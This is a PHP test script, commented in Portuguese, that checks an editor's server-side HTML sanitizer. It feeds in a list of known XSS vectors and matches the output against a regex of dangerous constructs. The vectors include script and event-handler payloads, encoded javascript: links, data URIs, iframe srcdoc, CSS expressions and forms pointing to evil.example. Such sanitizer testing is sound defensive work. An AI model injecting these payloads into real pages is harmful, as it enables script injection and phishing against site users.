<?php
/**
 * Testes da limpeza no servidor:  php php/tests/test-sanitize.php
 * Vetores de XSS conhecidos (OWASP) + blocos do editor que precisam sobreviver.
 */
require __DIR__ . '/../dtext-sanitize.php';

$fail = 0;
$ok = 0;
function check(string $name, bool $cond, string $detail = ''): void
{
    global $fail, $ok;
    if ($cond) {
        $ok++;
    } else {
        $fail++;
        echo "FALHOU: $name\n  $detail\n";
    }
}

/* ---- Ataques: nada executável pode sobrar ---- */
$attacks = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<IMG SRC="javascript:alert(1)">',
    '<a href="javascript:alert(1)">x</a>',
    '<a href="JaVaScRiPt:alert(1)">x</a>',
    '<a href="java&#x09;script:alert(1)">x</a>',
    "<a href=\"java\tscript:alert(1)\">x</a>",
    '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
    '<a href=" javascript:alert(1)">x</a>',
    '<a href="vbscript:msgbox(1)">x</a>',
    '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    '<svg onload=alert(1)><circle/></svg>',
    '<svg><script>alert(1)</script></svg>',
    '<math><mtext><script>alert(1)</script></mtext></math>',
    '<iframe src="https://evil.example/"></iframe>',
    '<iframe src="javascript:alert(1)"></iframe>',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<object data="x.swf"></object><embed src="x.swf">',
    '<body onload=alert(1)>',
    '<div style="background:url(javascript:alert(1))">x</div>',
    '<div style="width:expression(alert(1))">x</div>',
    '<div style="behavior:url(x.htc)">x</div>',
    '<div style="background:u\\72l(javascript:alert(1))">x</div>',
    '<div style="position:fixed;top:0;left:0;width:100%;height:100%">falso login</div>',
    '<form action="https://evil.example"><input name=senha></form>',
    '<input type="text" onfocus=alert(1) autofocus>',
    '<details open ontoggle=alert(1)><summary>x</summary></details>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<base href="https://evil.example/">',
    '<link rel=stylesheet href="https://evil.example/x.css">',
    '<style>body{display:none}</style>',
    '<p>ok<!-- <script>alert(1)</script> --></p>',
    '<a href="https://ok.example" onclick="alert(1)">x</a>',
    '<div data-thumb="javascript:alert(1)">x</div>',
    '<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>',
    '<p xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)">x</p>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<textarea><img src=x onerror=alert(1)></textarea>',
    '<video><source onerror=alert(1)></video>',
    '<a href="blob:https://ok/1">x</a><img src="data:image/svg+xml;base64,PHN2Zz4=">',
];
$danger = '~<\s*(script|svg|math|object|embed|form|meta|base|link|style|textarea|video|source)\b|\son[a-z]+\s*=|javascript:|vbscript:|data:text|data:image/svg|expression\s*\(|behavior\s*:|position\s*:\s*fixed|evil\.example|srcdoc~i';
foreach ($attacks as $a) {
    $out = dtext_sanitize($a);
    check('ataque: ' . $a, !preg_match($danger, html_entity_decode($out, ENT_QUOTES | ENT_HTML5, 'UTF-8')), 'saída: ' . $out);
}

/* ---- Conteúdo do editor que precisa continuar igual ---- */
$keep = [
    'texto' => '<h2>Título</h2><p>Olá <b>mundo</b>, <i>itálico</i>, <a href="https://www.example.com" target="_blank" rel="noopener">link</a> e acentuação: ção, ü, “aspas”, — travessão, 😀.</p>',
    'galeria' => '<div class="dt-gallery" data-title="Cidade" style="clear:both;margin:0 0 1.5em;"><p class="dt-gallery-title" style="margin:0 0 8px;font-weight:bold;">Galeria de Fotos</p><a class="dt-gallery-cover" href="https://picsum.photos/id/58/1200/800" style="position:relative;display:block;overflow:hidden;border-radius:8px;"><img src="https://picsum.photos/id/58/1200/800" alt="Cidade" style="display:block;width:100%;object-fit:cover;"><span class="dt-gallery-badge" style="position:absolute;right:12px;bottom:12px;">▦ 2 fotos</span></a><div class="dt-gallery-items" hidden style="display:none;"><a class="dt-gallery-item" href="https://picsum.photos/id/58/1200/800" data-thumb="https://picsum.photos/id/58/300/300" data-alt="Foto 58"></a></div></div>',
    'video' => '<figure class="dt-video" data-id="dQw4w9WgXcQ" style="margin:0 0 1em"><div class="dt-video-frame" style="position:relative;padding-top:56.25%"><iframe src="https://www.youtube-nocookie.com/embed/dQw4w9WgXcQ" title="YouTube" frameborder="0" allow="accelerometer; autoplay; encrypted-media; picture-in-picture" allowfullscreen loading="lazy" referrerpolicy="strict-origin-when-cross-origin" style="position:absolute;inset:0;width:100%;height:100%;border:0"></iframe></div></figure>',
    'colunas' => '<div class="dt-columns" data-columns="2" style="display:flex;flex-wrap:wrap;gap:1.5em;margin:0 0 1em"><div class="dt-col" style="flex:1 1 14em;min-width:0"><h3>A</h3></div><div class="dt-col" style="flex:1 1 14em;min-width:0"><p>B</p></div></div>',
    'recolher' => '<details class="dt-collapse" style="margin:0 0 1em"><summary style="cursor:pointer">Leia mais</summary><div class="dt-collapse-body"><p>oculto</p></div></details>',
    'tabela' => '<table style="border-collapse:collapse;width:100%"><thead><tr><th style="border:1px solid #ccc">A</th></tr></thead><tbody><tr><td colspan="2">1</td></tr></tbody></table>',
    'tarefas' => '<ul class="dt-todo" style="list-style:none"><li class="dt-todo-item" data-checked="true"><input type="checkbox" class="dt-todo-check" checked disabled>Feito</li></ul>',
    'arquivo' => '<div class="dt-file" data-ext="pdf" data-size="1200"><a class="dt-file-name" href="/uploads/arquivos/2026/12/edital.pdf" download>Edital</a></div>',
    'imagem' => '<figure class="dt-image" data-align="right" style="float:right;width:40%"><img src="/uploads/foto.jpg" alt="Foto" style="display:block;width:100%"><figcaption>Legenda</figcaption></figure>',
];
foreach ($keep as $name => $html) {
    $out = dtext_sanitize($html);
    $norm = function ($h) {
        $r = dtext_parse_html($h);
        return $r ? dtext_inner_html($r) : '';
    };
    check('mantém ' . $name, $out === $norm($html), "entrada: " . $norm($html) . "\n  saída:   " . $out);
}

/* ---- Ajustes esperados ---- */
check('noopener', strpos(dtext_sanitize('<a href="https://x.com" target="_blank">x</a>'), 'rel="noopener"') !== false);
check('Word', dtext_sanitize('<p class="MsoNormal" style="mso-spacerun:yes;color:red">x<o:p></o:p></p>') === '<p style="color:red">x</p>', dtext_sanitize('<p class="MsoNormal" style="mso-spacerun:yes;color:red">x<o:p></o:p></p>'));
check('tag desconhecida mantém texto', dtext_sanitize('<custom-x><b>a</b></custom-x>') === '<b>a</b>', dtext_sanitize('<custom-x><b>a</b></custom-x>'));
check('vazio', dtext_sanitize('   ') === '');
check('contenteditable sai', strpos(dtext_sanitize('<div class="dt-gallery" contenteditable="false">x</div>'), 'contenteditable') === false);

/* ---- Contagem (igual à barra de status) ---- */
$st = dtext_text_stats('<h2>Título da notícia</h2><p>Um dois três, quatro <b>cinco</b>.</p><div class="dt-gallery"><p>Galeria de Fotos</p></div>');
check('contagem palavras', $st['words'] === 8, json_encode($st));
check('contagem caracteres', $st['chars'] === 45, json_encode($st));

echo "\n$ok ok, $fail falha(s) — PHP " . PHP_VERSION . "\n";
exit($fail ? 1 : 0);
